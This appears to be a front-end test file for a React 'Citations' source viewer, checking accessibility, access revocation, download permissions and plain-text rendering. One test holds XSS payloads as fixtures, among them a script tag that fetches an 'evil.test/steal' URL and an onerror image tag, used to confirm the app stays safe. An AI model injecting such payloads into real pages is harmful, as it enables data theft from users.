import { render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { type Citation, type CitationView, setCsrfToken } from '../../lib/api'
import { CITATION_STATUS_MESSAGES, messageFor } from '../../lib/errors'
import { apiError, callsTo, json, mockFetch } from '../../test/fetch'
import { HOSTILE_NAME } from '../../test/fixtures'
import { Citations } from './Citations'
import { useCitationViewer } from './useCitationViewer'

const ORG = 'org-acme'
const CONV = '6f1c1a52-8a52-4f55-9a3e-7f1f6b1d2c11'
const MSG = '0b9d2f5e-3c1a-4d7e-9f00-1a2b3c4d5e6f'
const route = (n: number) => `GET /api/conversations/${CONV}/messages/${MSG}/citations/${n}`
const ORIGINAL = 'GET /api/knowledge-bases/kb-contrats/documents/doc-1/original'

const citation = (n: number, extra: Partial<Citation> = {}): Citation => ({
  n,
  chunk_id: `chunk-${n}`,
  document_id: `doc-${n}`,
  document_name: n === 1 ? 'Contrat-A.pdf' : 'Avenant.docx',
  knowledge_base_id: 'kb-contrats',
  knowledge_base_name: 'Contrats',
  address:
    n === 1
      ? { location_kind: 'page', page_start: 4, page_end: 4, heading_path: ['Article 9'] }
      : { location_kind: 'none', page_start: null, page_end: null, heading_path: [] },
  // The text the answer was built on: never shown, the server is asked again at each opening.
  text: `Texte de la réponse, passage ${n}.`,
  drive_path: null,
  ...extra,
})

const available = (n: number, extra: Partial<Citation> = {}): CitationView => ({
  status: 'available',
  citation: citation(n, { text: `Texte relu à l'ouverture, passage ${n}.`, ...extra }),
})

function Harness({
  citations,
  canDownload = true,
}: {
  citations: Citation[]
  canDownload?: boolean
}) {
  const viewer = useCitationViewer(ORG, CONV, MSG)
  return (
    <Citations orgId={ORG} citations={citations} viewer={viewer} canDownload={canDownload} />
  )
}

const list = () => screen.getByRole('list', { name: 'Sources' })
const toggle = (n: number) => screen.getByRole('button', { name: new RegExp(`^\\[${n}\\]`) })
const region = (n: number) => screen.findByRole('region', { name: `Source ${n}` })

const { createObjectURL: savedCreate, revokeObjectURL: savedRevoke } = URL

beforeEach(() => setCsrfToken('csrf-eve'))
afterEach(() => {
  setCsrfToken(null)
  vi.restoreAllMocks()
  URL.createObjectURL = savedCreate
  URL.revokeObjectURL = savedRevoke
})

describe('Sources', () => {
  it('liste numérotée ouvrable au clavier', async () => {
    const spy = mockFetch({ [route(1)]: json(available(1)), [route(2)]: json(available(2)) })
    render(<Harness citations={[citation(1), citation(2)]} />)

    const items = within(list()).getAllByRole('listitem')
    expect(items).toHaveLength(2)
    expect(toggle(1)).toHaveAccessibleName('[1] Contrat-A.pdf · Article 9 › page 4')
    expect(toggle(2)).toHaveAccessibleName('[2] Avenant.docx')
    expect(toggle(1)).toHaveAttribute('aria-expanded', 'false')
    // Nothing is opened, nor asked, before the user opens a citation.
    expect(screen.queryByText(/passage 1/)).not.toBeInTheDocument()
    expect(spy).not.toHaveBeenCalled()

    await userEvent.tab()
    expect(toggle(1)).toHaveFocus()
    await userEvent.keyboard('{Enter}')

    const opened = await region(1)
    expect(within(opened).getByText("Texte relu à l'ouverture, passage 1.")).toBeInTheDocument()
    expect(within(opened).getByText('Contrat-A.pdf')).toBeInTheDocument()
    expect(within(opened).getByText('Article 9 › page 4')).toBeInTheDocument()
    expect(toggle(1)).toHaveAttribute('aria-expanded', 'true')
    expect(toggle(1)).toHaveAttribute('aria-controls', opened.id)
    expect(screen.queryByText('Texte de la réponse, passage 1.')).not.toBeInTheDocument()

    // Enter again closes it, without asking the server.
    await userEvent.keyboard('{Enter}')
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(toggle(1)).toHaveAttribute('aria-expanded', 'false')
    expect(callsTo(spy, route(1))).toHaveLength(1)

    await userEvent.tab()
    expect(toggle(2)).toHaveFocus()
    await userEvent.keyboard(' ')
    expect(
      within(await region(2)).getByText("Texte relu à l'ouverture, passage 2."),
    ).toBeInTheDocument()
    const [call] = callsTo(spy, route(2))
    expect(call.headers.get('X-Organization-Id')).toBe(ORG)
  })

  it('ouverte depuis la liste : le focus reste sur son bouton, et y revient à la fermeture', async () => {
    // T085: only a marker of the answer, far from the list, moves the focus to the citation.
    mockFetch({ [route(1)]: json(available(1)) })
    render(<Harness citations={[citation(1), citation(2)]} />)

    await userEvent.click(toggle(1))
    const opened = await region(1)
    expect(toggle(1)).toHaveFocus()
    expect(within(opened).getByText('Source 1')).toHaveAttribute('tabindex', '-1')

    await userEvent.click(within(opened).getByRole('button', { name: 'Fermer la source 1' }))
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(toggle(1)).toHaveFocus()
    expect(toggle(1)).toHaveAttribute('aria-expanded', 'false')

    await userEvent.keyboard('{Enter}')
    await within(await region(1)).findByText("Texte relu à l'ouverture, passage 1.")
    within(await region(1)).getByRole('button', { name: "Télécharger l'original" }).focus()
    await userEvent.keyboard('{Escape}')
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(toggle(1)).toHaveFocus()

    // FR-33 (spec 025): also while the focus is still on the button of the list.
    await userEvent.keyboard('{Enter}')
    await region(1)
    expect(toggle(1)).toHaveFocus()
    await userEvent.keyboard('{Escape}')
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(toggle(1)).toHaveFocus()
  })

  it('chaque ouverture rappelle le serveur', async () => {
    // Eve lost her access to the base between two openings (FR-49): no cache.
    const spy = mockFetch({
      [route(1)]: [json(available(1)), json({ status: 'access_removed', citation: null })],
    })
    render(<Harness citations={[citation(1)]} />)

    await userEvent.click(toggle(1))
    expect(
      within(await region(1)).getByText("Texte relu à l'ouverture, passage 1."),
    ).toBeInTheDocument()
    await userEvent.click(toggle(1))
    await userEvent.click(toggle(1))

    expect(
      await within(await region(1)).findByText(CITATION_STATUS_MESSAGES.access_removed),
    ).toBeInTheDocument()
    expect(screen.queryByText(/passage 1/)).not.toBeInTheDocument()
    expect(callsTo(spy, route(1))).toHaveLength(2)
  })

  it.each(['document_deleted', 'access_removed'] as const)(
    'document supprimé / accès retiré : aucun texte [%s]',
    async (status) => {
      mockFetch({ [route(1)]: json({ status, citation: null }) })
      const { container } = render(
        <Harness citations={[citation(1, { text: 'Passage confidentiel RH.' })]} />,
      )

      await userEvent.click(toggle(1))

      const opened = await region(1)
      expect(await within(opened).findByText(CITATION_STATUS_MESSAGES[status])).toBeInTheDocument()
      expect(container).not.toHaveTextContent('Passage confidentiel RH.')
      expect(container).not.toHaveTextContent(/passage 1/)
      expect(
        screen.queryByRole('button', { name: "Télécharger l'original" }),
      ).not.toBeInTheDocument()
    },
  )

  it("Propriétaire ou Admin non membre : message du refus, aucun texte", async () => {
    mockFetch({ [route(1)]: apiError(403, 'not_a_knowledge_base_member') })
    const { container } = render(<Harness citations={[citation(1)]} />)

    await userEvent.click(toggle(1))

    expect(await screen.findByRole('alert')).toHaveTextContent(
      messageFor('not_a_knowledge_base_member'),
    )
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
    expect(container).not.toHaveTextContent(/passage 1/)
    expect(
      screen.queryByRole('button', { name: "Télécharger l'original" }),
    ).not.toBeInTheDocument()
  })

  it("télécharger l'original : Blob enregistré par un lien download", async () => {
    const bytes = new Uint8Array([0x25, 0x50, 0x44, 0x46])
    const spy = mockFetch({
      [route(1)]: json(available(1, { document_name: 'Contrat été.pdf' })),
      [ORIGINAL]: () =>
        new Response(bytes, { headers: { 'Content-Type': 'application/octet-stream' } }),
    })
    const created: Blob[] = []
    const createObjectURL = vi.fn((blob: Blob) => {
      created.push(blob)
      return 'blob:http://localhost/original-1'
    })
    const revokeObjectURL = vi.fn()
    // jsdom has no object URLs: both are stubbed, then put back (afterEach).
    URL.createObjectURL = createObjectURL
    URL.revokeObjectURL = revokeObjectURL
    const clicked: { href: string; download: string; connected: boolean }[] = []
    vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(function (
      this: HTMLAnchorElement,
    ) {
      clicked.push({ href: this.href, download: this.download, connected: this.isConnected })
    })
    const open = vi.spyOn(window, 'open')
    render(<Harness citations={[citation(1)]} />)
    await userEvent.click(toggle(1))

    await userEvent.click(
      within(await region(1)).getByRole('button', { name: "Télécharger l'original" }),
    )

    await vi.waitFor(() =>
      expect(revokeObjectURL).toHaveBeenCalledWith('blob:http://localhost/original-1'),
    )
    expect(created).toHaveLength(1)
    expect(new Uint8Array(await created[0].arrayBuffer())).toEqual(bytes)
    // Saved as a file under the name read at the opening, never shown by the application.
    expect(clicked).toEqual([
      { href: 'blob:http://localhost/original-1', download: 'Contrat été.pdf', connected: true },
    ])
    expect(document.querySelector('a')).toBeNull()
    expect(open).not.toHaveBeenCalled()
    expect(callsTo(spy, ORIGINAL)[0].headers.get('X-Organization-Id')).toBe(ORG)
  })

  it('hides the original without knowledge_bases:use', async () => {
    // Spec 009, AC-14, AC-15: a Guest reads the passage cited; the route of the original is refused.
    mockFetch({ [route(1)]: json(available(1)) })
    render(<Harness citations={[citation(1)]} canDownload={false} />)

    await userEvent.click(toggle(1))

    const opened = await region(1)
    expect(within(opened).getByText("Texte relu à l'ouverture, passage 1.")).toBeInTheDocument()
    expect(within(opened).getByText('Contrat-A.pdf')).toBeInTheDocument()
    expect(
      within(opened).queryByRole('button', { name: "Télécharger l'original" }),
    ).not.toBeInTheDocument()
  })

  it("téléchargement refusé : message propre au code", async () => {
    mockFetch({
      [route(1)]: json(available(1)),
      [ORIGINAL]: apiError(404, 'document_not_found'),
    })
    render(<Harness citations={[citation(1)]} />)
    await userEvent.click(toggle(1))

    await userEvent.click(
      within(await region(1)).getByRole('button', { name: "Télécharger l'original" }),
    )

    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('document_not_found'))
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
  })

  it('contenu piégé affiché en texte brut', async () => {
    // AC-75: a script tag and a remote Markdown image in the passage, the document name and a
    // heading; the guard of `src/test/setup.ts` fails the test on any other request.
    const script = '<script>fetch("https://evil.test/steal")</script>'
    const image = '![x](https://evil.test/pixel.png)'
    const link = '<a href="https://evil.test">clic</a>'
    const hostile: Partial<Citation> = {
      document_name: `${script}.md`,
      address: {
        location_kind: 'none',
        page_start: null,
        page_end: null,
        heading_path: [image, '<img src=x onerror=alert(1)>'],
      },
      text: `${script} ${image} ${link}`,
    }
    const spy = mockFetch({ [route(1)]: json(available(1, hostile)) })
    const { container } = render(<Harness citations={[citation(1, hostile)]} />)

    expect(toggle(1)).toHaveAccessibleName(
      `[1] ${script}.md · ${image} › <img src=x onerror=alert(1)>`,
    )
    await userEvent.click(toggle(1))

    const opened = await region(1)
    expect(within(opened).getByText(`${script} ${image} ${link}`)).toBeInTheDocument()
    expect(within(opened).getByText(`${script}.md`)).toBeInTheDocument()
    expect(within(opened).getByText(`${image} › <img src=x onerror=alert(1)>`)).toBeInTheDocument()
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    expect(container.innerHTML).not.toContain('<script')
    expect(spy).toHaveBeenCalledTimes(1)
  })

  it('chemin Drive en texte brut', async () => {
    // Spec 006 (FR-52, FR-63): the path is a part of the address; no original to download (FR-49).
    const drive = { document_name: HOSTILE_NAME, drive_path: ['Contrats partagés', HOSTILE_NAME] }
    const spy = mockFetch({ [route(1)]: json(available(1, drive)) })
    const { container } = render(<Harness citations={[citation(1, drive), citation(2)]} />)

    const address = `Contrats partagés › ${HOSTILE_NAME} · Article 9 › page 4`
    expect(toggle(1)).toHaveTextContent(`[1] ${HOSTILE_NAME} · ${address}`)
    await userEvent.click(toggle(1))
    const opened = await region(1)
    expect(await within(opened).findByText(address)).toBeInTheDocument()
    expect(
      within(opened).queryByRole('button', { name: "Télécharger l'original" }),
    ).not.toBeInTheDocument()
    expect(container.querySelector('script, img, a')).toBeNull()
    expect(spy).toHaveBeenCalledOnce()
  })
})
